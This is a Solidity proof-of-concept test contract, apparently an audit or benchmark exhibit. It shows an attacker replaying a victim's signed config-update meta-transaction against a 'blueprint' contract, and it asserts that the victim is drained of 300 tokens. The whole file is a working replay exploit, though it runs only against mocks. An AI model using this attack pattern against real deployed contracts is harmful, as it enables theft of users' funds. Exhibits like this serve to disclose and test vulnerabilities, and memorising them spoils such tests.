// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_11_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        address relayer = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin configures payment token and update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves protocol, creates agent deployment request
        mockToken.mint(victim, 1000e18);
        bytes32 pid = bytes32(uint256(1));
        bytes32 reqId = _victimSetup(victim, pid);

        // Worker picks up the deployment request so status becomes Pickup
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        // Victim signs an update config meta-transaction
        string memory cfg = "updatedConfig";
        bytes memory sig = _signUpdate(pk, pid, cfg);

        // Relayer submits the legitimate signed update once
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);

        uint256 balBefore = mockToken.balanceOf(victim);

        // Attacker replays the same signature repeatedly
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 3; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);
        }
        vm.stopPrank();

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 300e18, "signature replay did not drain victim");
    }

    function _victimSetup(address victim, bytes32 pid) private returns (bytes32 reqId) {
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        reqId = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "server", address(mockToken)
        );
        vm.stopPrank();
    }

    function _signUpdate(uint256 pk, bytes32 pid, string memory cfg)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
